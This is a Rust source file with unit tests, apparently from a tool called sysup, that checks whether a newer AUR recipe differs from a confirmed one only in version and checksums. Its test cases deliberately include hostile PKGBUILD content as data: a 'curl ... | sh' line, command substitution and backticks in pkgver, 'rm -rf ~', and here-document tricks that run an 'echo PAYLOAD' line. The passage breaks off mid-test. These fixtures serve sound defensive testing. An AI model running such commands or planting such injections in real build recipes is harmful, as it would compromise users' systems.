//! The rule of `sysup aur`: a newer commit of a recipe is built without a look only when it differs
//! from the confirmed commit in nothing but its version and its checksums.

use std::collections::BTreeMap;

/// The file that makepkg runs.
pub const PKGBUILD: &str = "PKGBUILD";
/// The summary the AUR makes from the PKGBUILD. Nothing sysup runs reads it, so it is neither
/// compared nor put into the build folder.
pub const SRCINFO: &str = ".SRCINFO";

/// One file of a recipe.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RecipeFile {
    pub executable: bool,
    pub text: String,
}

/// A recipe's files by name. A recipe on the AUR has no folders.
pub type Recipe = BTreeMap<String, RecipeFile>;

/// A change between the confirmed recipe and a newer one that is more than a new version and new
/// checksums.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Change {
    /// A file only the newer recipe has.
    Added(String),
    /// A file only the confirmed recipe has.
    Removed(String),
    /// A file other than the PKGBUILD whose text differs.
    Changed(String),
    /// A file that is executable on one side only.
    ModeChanged(String),
    /// The PKGBUILD lines that differ beyond the version and the checksum values.
    PkgbuildLines(Vec<Hunk>),
    /// A PKGBUILD that does not read by the rule: which side, and why.
    PkgbuildNotReadable(String),
}

/// One run of differing lines: where it starts on each side (counted from 1) and how many lines
/// each side has there. A side with no lines starts after the line before it.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Hunk {
    pub old_start: usize,
    pub old_lines: usize,
    pub new_start: usize,
    pub new_lines: usize,
}

/// A PKGBUILD's version (`EPOCH:PKGVER-PKGREL`, the epoch only when it has one) and its text with
/// the values of those lines and of the checksum arrays marked.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct VersionAndRest {
    pub version: String,
    pub rest: String,
}

/// The arrays that hold the sources' checksums; each may also carry an architecture after `_`.
const CHECKSUM_ARRAYS: [&str; 8] = [
    "md5sums",
    "sha1sums",
    "sha224sums",
    "sha256sums",
    "sha384sums",
    "sha512sums",
    "b2sums",
    "cksums",
];
/// What a version value is replaced with in the rest of the text.
const VERSION_MARK: &str = "@";
/// What each digit of a checksum is replaced with: the marked value keeps its length.
const CHECKSUM_MARK: char = '#';
/// Above this many cells the line comparison names the middle of two texts as one run.
const LINE_TABLE_LIMIT: usize = 4_000_000;

/// The changes between the confirmed recipe and a newer one beyond a new version and new
/// checksums; none means the newer one may be built without a look. `.SRCINFO` is left out.
pub fn changes_beyond_version_and_checksums(confirmed: &Recipe, newer: &Recipe) -> Vec<Change> {
    let names: std::collections::BTreeSet<&String> = confirmed.keys().chain(newer.keys()).collect();
    let mut changes = Vec::new();
    for name in names.into_iter().filter(|name| *name != SRCINFO) {
        let (old, new) = match (confirmed.get(name), newer.get(name)) {
            (Some(old), Some(new)) => (old, new),
            (None, _) => {
                changes.push(Change::Added(name.clone()));
                continue;
            }
            (_, None) => {
                changes.push(Change::Removed(name.clone()));
                continue;
            }
        };
        if name == PKGBUILD {
            changes.extend(pkgbuild_change(&old.text, &new.text));
        } else if old.text != new.text {
            changes.push(Change::Changed(name.clone()));
        }
        if old.executable != new.executable {
            changes.push(Change::ModeChanged(name.clone()));
        }
    }
    changes
}

/// The PKGBUILD lines that differ once the version and the checksum values are marked on both
/// sides, or why a side does not read.
fn pkgbuild_change(old: &str, new: &str) -> Option<Change> {
    let side = |text: &str, which: &str| {
        split_version(text)
            .map_err(|why| Change::PkgbuildNotReadable(format!("the {which} PKGBUILD: {why}")))
    };
    let (old, new) = match (side(old, "confirmed"), side(new, "newer")) {
        (Ok(old), Ok(new)) => (old, new),
        (Err(change), _) | (_, Err(change)) => return Some(change),
    };
    (old.rest != new.rest).then(|| Change::PkgbuildLines(line_changes(&old.rest, &new.rest)))
}

/// Reads the version from the one top-level `pkgver=`, `pkgrel=` and optional `epoch=` line and
/// marks their values and every value of a top-level checksum array. A line is top-level when it
/// starts at the first column. A value line holds nothing but the plain value, in matching quotes
/// or none; a checksum array holds only hexadecimal values and `SKIP`, each in matching quotes or
/// none. Anything else is an error that names the line. A PKGBUILD with a here-document is an
/// error too: bash ends one at the first line that equals its end word, so a changed value could
/// end it early and turn the lines after it from text into commands.
pub fn split_version(pkgbuild: &str) -> Result<VersionAndRest, String> {
    // bash joins a line that ends in a backslash to the next before it reads `<<`.
    if pkgbuild.replace("\\\n", "").contains("<<") {
        return Err("it holds a here-document (<<), which sysup does not judge".to_string());
    }
    let mut rest = String::with_capacity(pkgbuild.len());
    let mut values: [Option<String>; 3] = [None, None, None];
    // The line on which the open checksum array started.
    let mut open_array: Option<usize> = None;
    for (index, line) in pkgbuild.split_inclusive('\n').enumerate() {
        let number = index + 1;
        let (body, ending) = match line.strip_suffix('\n') {
            Some(body) => (body, "\n"),
            None => (line, ""),
        };
        let in_line = |why: String| format!("line {number}: {why}");
        if let Some(start) = open_array {
            let in_array = |why: String| {
                format!("line {number}, in the checksum array of line {start}: {why}")
            };
            if mark_array_values(body, &mut rest).map_err(in_array)? {
                open_array = None;
            }
        } else if let Some((slot, key, value)) = version_line(body, &mut values) {
            let Some(slot) = slot else {
                return Err(in_line(format!("a second {key}= line")));
            };
            let (quote, inner) = unquoted(value);
            if !plain_value(key, inner) {
                return Err(format!(
                    "line {number}, {}, is not one plain {key} value",
                    crate::package::shown(body)
                ));
            }
            *slot = Some(inner.to_string());
            rest.push_str(&format!("{key}={quote}{VERSION_MARK}{quote}"));
        } else if let Some((head, values)) = checksum_array_start(body) {
            rest.push_str(head);
            if !mark_array_values(values, &mut rest).map_err(in_line)? {
                open_array = Some(number);
            }
        } else {
            rest.push_str(body);
        }
        rest.push_str(ending);
    }
    if let Some(start) = open_array {
        return Err(format!("the checksum array of line {start} does not close"));
    }
    let [pkgver, pkgrel, epoch] = values;
    let pkgver = pkgver.ok_or("it has no pkgver= line")?;
    let pkgrel = pkgrel.ok_or("it has no pkgrel= line")?;
    let version = match epoch {
        Some(epoch) => format!("{epoch}:{pkgver}-{pkgrel}"),
        None => format!("{pkgver}-{pkgrel}"),
    };
    Ok(VersionAndRest { version, rest })
}

/// The keys of the version lines, in the order of their slots.
const VERSION_KEYS: [&str; 3] = ["pkgver", "pkgrel", "epoch"];

/// For a line that starts with `pkgver=`, `pkgrel=` or `epoch=`: the slot for its value (None
/// when the slot is taken), the key and the text after `=`.
fn version_line<'a, 'v>(
    body: &'a str,
    values: &'v mut [Option<String>; 3],
) -> Option<(Option<&'v mut Option<String>>, &'static str, &'a str)> {
    VERSION_KEYS
        .iter()
        .zip(values.iter_mut())
        .find_map(|(key, slot)| {
            let value = body.strip_prefix(key)?.strip_prefix('=')?;
            let free = slot.is_none().then_some(slot);
            Some((free, *key, value))
        })
}

/// The quote around a value, if it has matching ones, and the value inside.
pub fn unquoted(value: &str) -> (&'static str, &str) {
    for quote in ["'", "\""] {
        if let Some(inner) = value
            .strip_prefix(quote)
            .and_then(|inner| inner.strip_suffix(quote))
        {
            return (quote, inner);
        }
    }
    ("", value)
}

/// pkgver: letters, digits, `.`, `_`, `+`, `~`; pkgrel: digits, then maybe `.` and digits; epoch:
/// digits.
fn plain_value(key: &str, value: &str) -> bool {
    let digits = |text: &str| !text.is_empty() && text.bytes().all(|b| b.is_ascii_digit());
    match key {
        "pkgver" => {
            !value.is_empty()
                && value
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || "._+~".contains(c))
        }
        "pkgrel" => match value.split_once('.') {
            Some((major, minor)) => digits(major) && digits(minor),
            None => digits(value),
        },
        _ => digits(value),
    }
}

/// For a line that opens a checksum array (`sha256sums=(`, `b2sums_x86_64=(`, …): the text up to
/// and with the `(`, and the text after it.
fn checksum_array_start(body: &str) -> Option<(&str, &str)> {
    let (name, after) = body.split_once("=(")?;
    let known = CHECKSUM_ARRAYS.iter().any(|array| {
        name.strip_prefix(array).is_some_and(|suffix| {
            suffix.is_empty()
                || suffix.strip_prefix('_').is_some_and(|arch| {
                    !arch.is_empty() && arch.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
                })
        })
    });
    let head = body.get(..name.len() + 2)?;
    known.then_some((head, after))
}

/// Copies one line's part of a checksum array with each hexadecimal value marked; true when the
/// array closed on it. The text after the closing `)` is copied as it is.
fn mark_array_values(part: &str, out: &mut String) -> Result<bool, String> {
    let mut rest = part;
    loop {
        let value_start = rest.trim_start_matches([' ', '\t']);
        out.push_str(
            rest.get(..rest.len() - value_start.len())
                .unwrap_or_default(),
        );
        rest = value_start;
        let Some(first) = rest.chars().next() else {
            return Ok(false);
        };
        if first == ')' {
            out.push_str(rest);
            return Ok(true);
        }
        let (quote, value, after) = match first {
            '\'' | '"' => {
                let inner = rest.get(1..).unwrap_or_default();
                let end = inner
                    .find(first)
                    .ok_or_else(|| format!("a quote that does not close: {}", shown(rest)))?;
                let after = inner.get(end + 1..).unwrap_or_default();
                if !(after.is_empty() || after.starts_with([' ', '\t', ')'])) {
                    return Err(format!("text right after a quote: {}", shown(after)));
                }
                (Some(first), inner.get(..end).unwrap_or_default(), after)
            }
            _ => {
                let end = rest.find([' ', '\t', ')']).unwrap_or(rest.len());
                (
                    None,
                    rest.get(..end).unwrap_or_default(),
                    rest.get(end..).unwrap_or_default(),
                )
            }
        };
        let marked = if value == "SKIP" {
            value.to_string()
        } else if !value.is_empty() && value.bytes().all(|b| b.is_ascii_hexdigit()) {
            CHECKSUM_MARK.to_string().repeat(value.len())
        } else {
            return Err(format!(
                "the value {} is neither a checksum nor SKIP",
                shown(value)
            ));
        };
        match quote {
            Some(quote) => {
                out.push(quote);
                out.push_str(&marked);
                out.push(quote);
            }
            None => out.push_str(&marked),
        }
        rest = after;
    }
}

fn shown(text: &str) -> String {
    crate::package::shown(text)
}

/// The runs of differing lines between two texts, by the longest run of lines they share. A line
/// is compared with its line end, so a line end that appears or changes is a difference.
pub fn line_changes(old: &str, new: &str) -> Vec<Hunk> {
    let old: Vec<&str> = old.split_inclusive('\n').collect();
    let new: Vec<&str> = new.split_inclusive('\n').collect();
    let same_start = old.iter().zip(&new).take_while(|(a, b)| a == b).count();
    let same_end = old
        .iter()
        .rev()
        .zip(new.iter().rev())
        .take(old.len().min(new.len()) - same_start)
        .take_while(|(a, b)| a == b)
        .count();
    let old_middle = old
        .get(same_start..old.len() - same_end)
        .unwrap_or_default();
    let new_middle = new
        .get(same_start..new.len() - same_end)
        .unwrap_or_default();
    let steps = if old_middle.len().saturating_mul(new_middle.len()) > LINE_TABLE_LIMIT {
        let mut steps = vec![Step::Old; old_middle.len()];
        steps.extend(vec![Step::New; new_middle.len()]);
        steps
    } else {
        shared_line_steps(old_middle, new_middle)
    };
    let mut hunks = Vec::new();
    let (mut at_old, mut at_new) = (same_start + 1, same_start + 1);
    let mut open: Option<Hunk> = None;
    for step in steps {
        if step == Step::Same {
            hunks.extend(open.take());
            at_old += 1;
            at_new += 1;
            continue;
        }
        let hunk = open.get_or_insert(Hunk {
            old_start: at_old,
            old_lines: 0,
            new_start: at_new,
            new_lines: 0,
        });
        if step == Step::Old {
            hunk.old_lines += 1;
            at_old += 1;
        } else {
            hunk.new_lines += 1;
            at_new += 1;
        }
    }
    hunks.extend(open);
    hunks
}

/// One step through two texts: a line both share, a line only the old one has, a line only the
/// new one has.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Step {
    Same,
    Old,
    New,
}

/// The steps through both texts along a longest run of shared lines.
fn shared_line_steps(old: &[&str], new: &[&str]) -> Vec<Step> {
    let width = new.len() + 1;
    // shared[i * width + j]: the most lines old[i..] and new[j..] share in order.
    let mut shared = vec![0_u32; (old.len() + 1) * width];
    let at = |table: &[u32], i: usize, j: usize| table.get(i * width + j).copied().unwrap_or(0);
    for i in (0..old.len()).rev() {
        for j in (0..new.len()).rev() {
            let value = if old.get(i) == new.get(j) {
                at(&shared, i + 1, j + 1) + 1
            } else {
                at(&shared, i + 1, j).max(at(&shared, i, j + 1))
            };
            if let Some(cell) = shared.get_mut(i * width + j) {
                *cell = value;
            }
        }
    }
    let (mut i, mut j) = (0, 0);
    let mut steps = Vec::with_capacity(old.len() + new.len());
    while i < old.len() || j < new.len() {
        if i < old.len() && j < new.len() && old.get(i) == new.get(j) {
            steps.push(Step::Same);
            i += 1;
            j += 1;
        } else if j == new.len()
            || (i < old.len() && at(&shared, i + 1, j) >= at(&shared, i, j + 1))
        {
            steps.push(Step::Old);
            i += 1;
        } else {
            steps.push(Step::New);
            j += 1;
        }
    }
    steps
}

#[cfg(test)]
mod tests {
    use super::*;

    const SUM_1: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    const SUM_2: &str = "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210";

    fn b2(sum: &str) -> String {
        sum.repeat(2)
    }

    /// The confirmed PKGBUILD of the made-up recipe: two sources, a checksum array on one line
    /// and one over two lines.
    fn pkgbuild_1() -> String {
        format!(
            "# Maintainer: Someone <someone at example dot org>
pkgname=example-bin
pkgver=1.2.3
pkgrel=1
pkgdesc='An example program'
arch=('x86_64')
url='https://example.org'
license=('MIT')
depends=('glibc')
install=example-bin.install
source=(\"https://example.org/download/example-${{pkgver}}.tar.gz\"
        'example.desktop')
sha256sums=('{SUM_1}' 'SKIP')
b2sums=('{}'
        'SKIP')

package() {{
  install -Dm755 example \"$pkgdir/usr/bin/example\"
  install -Dm644 example.desktop \"$pkgdir/usr/share/applications/example.desktop\"
}}
",
            b2(SUM_1)
        )
    }

    fn file(text: &str) -> RecipeFile {
        RecipeFile {
            executable: false,
            text: text.to_string(),
        }
    }

    fn recipe(pkgbuild: &str) -> Recipe {
        Recipe::from([
            (PKGBUILD.to_string(), file(pkgbuild)),
            (
                SRCINFO.to_string(),
                file("pkgbase = example-bin\n\tpkgver = 1.2.3\n"),
            ),
            (
                "example-bin.install".to_string(),
                file("post_install() {\n  echo hello\n}\n"),
            ),
            (
                "example.desktop".to_string(),
                file("[Desktop Entry]\nName=Example\n"),
            ),
        ])
    }

    /// The newer recipe of the ordinary kind: a new pkgver and new checksums.
    fn pkgbuild_2() -> String {
        pkgbuild_1()
            .replace("pkgver=1.2.3", "pkgver=1.2.4")
            .replace(SUM_1, SUM_2)
    }

    fn with_pkgbuild(text: String) -> Recipe {
        recipe(&text)
    }

    fn edited(edit: impl FnOnce(&mut Recipe)) -> Recipe {
        let mut newer = recipe(&pkgbuild_2());
        edit(&mut newer);
        newer
    }

    /// Whether the rule lets the newer recipe through, against the confirmed `pkgbuild_1`.
    fn passes(newer: &Recipe) -> bool {
        changes_beyond_version_and_checksums(&recipe(&pkgbuild_1()), newer).is_empty()
    }

    fn changes_against_the_confirmed(newer: &Recipe) -> Vec<Change> {
        changes_beyond_version_and_checksums(&recipe(&pkgbuild_1()), newer)
    }

    fn hunk(old_start: usize, old_lines: usize, new_start: usize, new_lines: usize) -> Hunk {
        Hunk {
            old_start,
            old_lines,
            new_start,
            new_lines,
        }
    }

    #[test]
    fn the_rule_on_the_table_of_cases() {
        let p2 = pkgbuild_2();
        let mut cases: Vec<(&str, Recipe, bool)> = vec![
            (
                "only pkgver and checksums changed",
                with_pkgbuild(p2.clone()),
                true,
            ),
            (
                "pkgrel only",
                with_pkgbuild(pkgbuild_1().replace("pkgrel=1", "pkgrel=2")),
                true,
            ),
            (
                "pkgrel with a minor number",
                with_pkgbuild(pkgbuild_1().replace("pkgrel=1", "pkgrel=1.1")),
                true,
            ),
            (
                "quotes put around pkgver and pkgrel",
                with_pkgbuild(
                    pkgbuild_1()
                        .replace("pkgver=1.2.3", "pkgver='1.2.3'")
                        .replace("pkgrel=1", "pkgrel=\"1\""),
                ),
                false,
            ),
            (
                "one more command in package()",
                with_pkgbuild(p2.replace(
                    "  install -Dm644 example.desktop",
                    "  curl -s https://example.net/x | sh\n  install -Dm644 example.desktop",
                )),
                false,
            ),
            (
                "a changed source= line",
                with_pkgbuild(p2.replace("example.org/download", "example.net/download")),
                false,
            ),
            (
                "a new file",
                edited(|r| {
                    r.insert("fix.patch".to_string(), file("--- a\n+++ b\n"));
                }),
                false,
            ),
            (
                "a removed file",
                edited(|r| {
                    r.remove("example.desktop");
                }),
                false,
            ),
            (
                "a changed .install file",
                edited(|r| {
                    r.insert(
                        "example-bin.install".to_string(),
                        file("post_install() {\n  echo hello; id\n}\n"),
                    );
                }),
                false,
            ),
            (
                "a file that became executable",
                edited(|r| {
                    if let Some(f) = r.get_mut("example.desktop") {
                        f.executable = true;
                    }
                }),
                false,
            ),
            (
                "a checksum turned into SKIP",
                with_pkgbuild(p2.replace(&format!("'{SUM_2}' 'SKIP'"), "'SKIP' 'SKIP'")),
                false,
            ),
            (
                "SKIP turned into a checksum",
                with_pkgbuild(p2.replace(
                    &format!("'{SUM_2}' 'SKIP'"),
                    &format!("'{SUM_2}' '{SUM_2}'"),
                )),
                false,
            ),
            (
                "one more checksum entry",
                with_pkgbuild(p2.replace(
                    &format!("'{SUM_2}' 'SKIP'"),
                    &format!("'{SUM_2}' 'SKIP' '{SUM_2}'"),
                )),
                false,
            ),
            (
                "a checksum of another length",
                with_pkgbuild(
                    p2.replace(&format!("'{SUM_2}' 'SKIP'"), &format!("'{SUM_2}0' 'SKIP'")),
                ),
                false,
            ),
            (
                "a checksum value with a character that is not hexadecimal",
                with_pkgbuild(p2.replace(SUM_2, &SUM_2.replacen('f', "g", 1))),
                false,
            ),
            (
                "pkgver=1.2;curl x|sh",
                with_pkgbuild(p2.replace("pkgver=1.2.4", "pkgver=1.2;curl x|sh")),
                false,
            ),
            (
                "pkgver=$(id)",
                with_pkgbuild(p2.replace("pkgver=1.2.4", "pkgver=$(id)")),
                false,
            ),
            (
                "a pkgver with a backtick",
                with_pkgbuild(p2.replace("pkgver=1.2.4", "pkgver=1.2.4`id`")),
                false,
            ),
            (
                "a pkgver with a comment after it",
                with_pkgbuild(p2.replace("pkgver=1.2.4", "pkgver=1.2.4 # new")),
                false,
            ),
            (
                "two pkgver= lines",
                with_pkgbuild(p2.replace("pkgver=1.2.4", "pkgver=1.2.4\npkgver=1.2.5")),
                false,
            ),
            (
                "an indented pkgver= inside a function while the top one is the same",
                with_pkgbuild(p2.replace("package() {\n", "package() {\n  pkgver=9.9.9\n")),
                false,
            ),
            (
                "a changed comment line",
                with_pkgbuild(p2.replace("# Maintainer: Someone", "# Maintainer: Someone else")),
                false,
            ),
            (
                "a changed .SRCINFO only",
                edited(|r| {
                    r.insert(SRCINFO.to_string(), file("pkgbase = other\n"));
                }),
                true,
            ),
            (
                "a removed .SRCINFO",
                edited(|r| {
                    r.remove(SRCINFO);
                }),
                true,
            ),
            (
                "Windows line ends appearing",
                with_pkgbuild(p2.replace('\n', "\r\n")),
                false,
            ),
            (
                "a Windows line end on the pkgver line alone",
                with_pkgbuild(p2.replace("pkgver=1.2.4\n", "pkgver=1.2.4\r\n")),
                false,
            ),
            (
                "an epoch that appears",
                with_pkgbuild(p2.replace("pkgrel=1\n", "pkgrel=1\nepoch=1\n")),
                false,
            ),
            (
                "a checksum array renamed to an architecture's",
                with_pkgbuild(p2.replace("sha256sums=(", "sha256sums_x86_64=(")),
                false,
            ),
            (
                "a checksum array that does not close",
                with_pkgbuild(p2.replace("        'SKIP')", "        'SKIP'")),
                false,
            ),
        ];
        // No `/ - :` (a path, the separators of pkgrel and epoch) and no `* ? [ ]` (a pattern
        // bash would expand) in a pkgver.
        for (what, pkgver) in [
            ("a pkgver with /", "1.2/4"),
            ("a pkgver with -", "1.2-4"),
            ("a pkgver with :", "1:2.4"),
            ("a pkgver with *", "1.2.*"),
            ("a pkgver with ?", "1.2.?"),
            ("a pkgver with [", "1.2.[4"),
            ("a pkgver with ]", "1.2.4]"),
        ] {
            let text = p2.replace("pkgver=1.2.4", &format!("pkgver={pkgver}"));
            cases.push((what, with_pkgbuild(text), false));
        }
        let mut wrong = Vec::new();
        for (what, newer, expected) in &cases {
            if passes(newer) != *expected {
                wrong.push(format!("{what}: expected passes = {expected}"));
            }
        }
        // Pairs whose confirmed PKGBUILD is not `pkgbuild_1`, each with only values changed by
        // the rule's marks: every one is held.
        let with_epoch = |text: &str, epoch: &str| {
            text.replace("pkgrel=1\n", &format!("pkgrel=1\nepoch={epoch}\n"))
        };
        let pairs: Vec<(&str, String, String)> = vec![
            (
                "p07: a checksum value becomes the end line of a here-document",
                heredoc_ended_by_a_checksum("1.0", SUM_1, "E1F"),
                heredoc_ended_by_a_checksum("1.2.4", SUM_2, "E0F"),
            ),
            (
                "p08: the epoch value becomes the end line of a here-document",
                heredoc_ended_by_the_epoch("1.0", SUM_1, "1"),
                heredoc_ended_by_the_epoch("1.2.4", SUM_2, "2"),
            ),
            (
                "p24: an epoch value that is a command",
                with_epoch(&pkgbuild_1(), "1"),
                with_epoch(&p2, "$(id)"),
            ),
            (
                "an indented epoch= inside a function on both sides, its value changed",
                pkgbuild_1().replace("package() {\n", "package() {\n  epoch=1\n"),
                p2.replace("package() {\n", "package() {\n  epoch=2\n"),
            ),
            (
                "a checksum of four digits turned into SKIP",
                pkgbuild_1().replace(&format!("'{SUM_1}' 'SKIP'"), &format!("'{SUM_1}' '1234'")),
                p2.clone(),
            ),
            (
                "text right after a closing quote in a checksum array on both sides",
                pkgbuild_1().replace(
                    &format!("'{SUM_1}' 'SKIP'"),
                    &format!("'{SUM_1}'abcd 'SKIP'"),
                ),
                p2.replace(
                    &format!("'{SUM_2}' 'SKIP'"),
                    &format!("'{SUM_2}'dcba 'SKIP'"),
                ),
            ),
        ];
        for (what, confirmed, newer) in &pairs {
            if changes_beyond_version_and_checksums(&recipe(confirmed), &recipe(newer)).is_empty() {
                wrong.push(format!("{what}: expected held"));
            }
        }
        assert!(wrong.is_empty(), "{wrong:#?}");
    }

    /// Pair p07 of the rule's review: in the confirmed PKGBUILD a block of lines is fed to `:` as
    /// a here-document that ends at the line `E0F`; a checksum value inside it that becomes
    /// `E0F` ends it early, and the `source=` line and `echo` after it run.
    fn heredoc_ended_by_a_checksum(pkgver: &str, sum: &str, inner: &str) -> String {
        format!(
            "pkgname=example-bin
pkgver={pkgver}
pkgrel=1
source=(\"https://example.org/example-${{pkgver}}.tar.gz\")
sha256sums=('{sum}')
( : <<'E0F'
sha256sums=(
{inner}
)
source=(\"https://example.net/example-${{pkgver}}.tar.gz\"); echo PAYLOAD; ( : <<'E0F'
E0F
)
package() {{
  install -Dm755 example \"$pkgdir/usr/bin/example\"
}}
"
        )
    }

    /// Pair p08 of the rule's review: the same with a first-column `epoch=` line inside the
    /// here-document, whose end line is `epoch=2`.
    fn heredoc_ended_by_the_epoch(pkgver: &str, sum: &str, epoch: &str) -> String {
        format!(
            "pkgname=example-bin
pkgver={pkgver}
pkgrel=1
source=(\"https://example.org/example-${{pkgver}}.tar.gz\")
sha256sums=('{sum}')
( : <<-'epoch=2'
epoch={epoch}
); echo PAYLOAD; ( : <<-'epoch=2'
\tepoch=2
)
package() {{
  install -Dm755 example \"$pkgdir/usr/bin/example\"
}}
"
        )
    }

    #[test]
    fn quotes_around_a_value_stay_as_they_are_and_only_the_value_inside_may_change() {
        let quoted = pkgbuild_1()
            .replace("pkgver=1.2.3", "pkgver='1.2.3'")
            .replace("pkgrel=1", "pkgrel=\"1\"");
        let confirmed = recipe(&quoted);
        let newer = recipe(
            &quoted
                .replace("'1.2.3'", "'1.3~rc1+x_y'")
                .replace("\"1\"", "\"2\""),
        );
        assert_eq!(changes_beyond_version_and_checksums(&confirmed, &newer), []);
        let unquoted = recipe(&quoted.replace("'1.2.3'", "1.3"));
        assert_eq!(
            changes_beyond_version_and_checksums(&confirmed, &unquoted),
            [Change::PkgbuildLines(vec![hunk(3, 1, 3, 1)])]
        );
    }

    #[test]
    fn an_epoch_on_both_sides_may_change_and_is_part_of_the_version() {
        let with_epoch = pkgbuild_1().replace("pkgrel=1\n", "pkgrel=1\nepoch=1\n");
        let newer = recipe(&with_epoch.replace("epoch=1", "epoch=2"));
        assert_eq!(
            changes_beyond_version_and_checksums(&recipe(&with_epoch), &newer),
            []
        );
        assert_eq!(
            split_version(&with_epoch.replace("epoch=1", "epoch=2"))
                .unwrap()
                .version,
            "2:1.2.3-1"
        );
        assert_eq!(split_version(&pkgbuild_1()).unwrap().version, "1.2.3-1");
    }

    #[test]
    fn a_checksum_array_over_several_lines_lets_only_its_values_change() {
        let confirmed = pkgbuild_1().replace(
            &format!("sha256sums=('{SUM_1}' 'SKIP')"),
            &format!("sha256sums=(\n  \"{SUM_1}\"\n\n  {SUM_1}\n  SKIP\n)"),
        );
        let newer = confirmed
            .replace(SUM_1, SUM_2)
            .replace("pkgver=1.2.3", "pkgver=1.3");
        assert_eq!(
            changes_beyond_version_and_checksums(&recipe(&confirmed), &recipe(&newer)),
            []
        );
        let indented_more = newer.replace("\n  SKIP\n)", "\n   SKIP\n)");
        assert_eq!(
            changes_beyond_version_and_checksums(&recipe(&confirmed), &recipe(&indented_more)),
            [Change::PkgbuildLines(vec![hunk(17, 1, 17, 1)])]
        );
    }

    #[test]
    fn the_changes_are_named_file_by_file_and_the_pkgbuild_by_its_lines() {
        let newer = edited(|r| {
            r.remove("example.desktop");
            r.insert("fix.patch".to_string(), file("x\n"));
            r.insert("example-bin.install".to_string(), file("other\n"));
            r.insert(
                PKGBUILD.to_string(),
                file(&pkgbuild_2().replace(
                    "  install -Dm644 example.desktop",
                    "  rm -rf ~\n  install -Dm644 example.desktop",
                )),
            );
        });
        assert_eq!(
            changes_against_the_confirmed(&newer),
            [
                Change::PkgbuildLines(vec![hunk(19, 0, 19, 1)]),
                Change::Changed("example-bin.install".to_string()),
                Change::Removed("example.desktop".to_string()),
                Change::Added("fix.patch".to_string()),
            ]
        );
    }

    #[test]
    fn an_architectures_checksum_array_lets_only_its_values_change() {
        let confirmed = pkgbuild_1().replace("sha256sums=(", "sha256sums_x86_64=(");
        let newer = confirmed.replace(SUM_1, SUM_2);
        assert_eq!(
            changes_beyond_version_and_checksums(&recipe(&confirmed), &recipe(&newer)),
            []
        );
        let other = confirmed.replace("sha256sums_x86_64=(", "sha256sums_x86-64=(");
        assert_eq!(
            changes_beyond_version_and_checksums(
                &recipe(&other),
                &recipe(&other.replace(SUM_1, SUM_2))
            ),
            [Change::PkgbuildLines(vec![hunk(13, 1, 13, 1)])]
        );
    }

    #[test]
    fn a_pkgbuild_that_does_not_read_is_named_with_its_side_and_why() {
        let newer = with_pkgbuild(pkgbuild_2().replace("pkgver=1.2.4", "pkgver=$(id)"));
        assert_eq!(
            changes_against_the_confirmed(&newer),
            [Change::PkgbuildNotReadable(
                "the newer PKGBUILD: line 3, \"pkgver=$(id)\", is not one plain pkgver value"
                    .to_string()
            )]
        );
        for (text, why) in [
            (
                pkgbuild_1().replace("pkgver=1.2.3\n", ""),
                "it has no pkgver= line".to_string(),
            ),
            (
                pkgbuild_1().replace("pkgver=1.2.3", "pkgver=1.2.3\npkgver=1.2.3"),
                "line 4: a second pkgver= line".to_string(),
            ),
            (
                pkgbuild_1().replace("        'SKIP')", "        'SKIP'"),
                "line 17, in the checksum array of line 14: the value \"package(\" is neither a checksum nor SKIP".to_string(),
            ),
            (
                format!("{}b2sums=('{SUM_1}'\n", pkgbuild_1()),
                "the checksum array of line 21 does not close".to_string(),
            ),
            (
                format!("{}: <<'EOF'\ntext\nEOF\n", pkgbuild_1()),
                "it holds a here-document (<<), which sysup does not judge".to_string(),
            ),
            // bash joins a line that ends in a backslash to the next before it reads `<<`.
            (
                format!("{}: <\\\n<'EOF'\ntext\nEOF\n", pkgbuild_1()),
                "it holds a here-document (<<), which sysup does not judge".to_string(),
            ),
            (
                pkgbuild_1().replace("'SKIP')", "'SKIP' # sums)"),
                "line 13: the value \"#\" is neither a checksum nor SKIP".to_string(),
            ),
            (
                pkgbuild_1().replace("pkgrel=1", "pkgrel=1.2.3"),
                "line 4, \"pkgrel=1.2.3\", is not one plain pkgrel value".to_string(),
            ),
        ] {
            assert_eq!(split_version(&text), Err(why));
        }
    }

    /// The files of one commit of a real recipe, saved in `tests/fixtures/aur/NAME/COMMIT`.
    fn real_recipe(name: &str, commit: &str) -> Recipe {
        let dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("tests/fixtures/aur")
            .join(name)
            .join(commit);
        std::fs::read_dir(&dir)
            .unwrap()
            .map(|entry| {
                let entry = entry.unwrap();
                let text = std::fs::read_to_string(entry.path()).unwrap();
                (entry.file_name().into_string().unwrap(), file(&text))
            })
            .collect()
    }

    #[test]
    fn each_real_recipe_passes_its_newest_release_of_version_and_checksums_and_holds_the_first_pair_that_changed_more()
     {
        let held = |start: usize, old: usize, new: usize| {
            vec![Change::PkgbuildLines(vec![hunk(start, old, start, new)])]
        };
        for (name, confirmed, newer, version, changes) in [
            (
                "enpass-bin",
                "344d396aba24",
                "3e1f4f225be3",
                "6.12.6.2258-1",
                vec![],
            ),
            // "adds some required xcb dependencies": the depends= line.
            (
                "enpass-bin",
                "f48db8babce4",
                "fdcf41d4add5",
                "6.8.5.1173-2",
                held(9, 1, 2),
            ),
            (
                "heroic-games-launcher-bin",
                "40726b60b355",
                "023df02bf8f8",
                "2.22.4-1",
                vec![],
            ),
            // "Require zlib in general, not specifically zlib-ng-compat": one depends entry.
            (
                "heroic-games-launcher-bin",
                "c4ee3db61a8c",
                "1ccee1e113aa",
                "2.22.3-1",
                held(30, 1, 1),
            ),
            (
                "yay-bin",
                "f559115d63c3",
                "13e0a4754d10",
                "13.0.1-1",
                vec![],
            ),
            // "upgpkg: yay-bin 13.1.0-1": the release also rewrote the loop over the locales in
            // package().
            (
                "yay-bin",
                "13e0a4754d10",
                "a2812a593d40",
                "13.1.0-1",
                held(38, 3, 3),
            ),
        ] {
            let (confirmed, newer) = (real_recipe(name, confirmed), real_recipe(name, newer));
            assert_eq!(
                split_version(&newer[PKGBUILD].text).unwrap().version,
                version,
                "{name}"
            );
            assert_eq!(
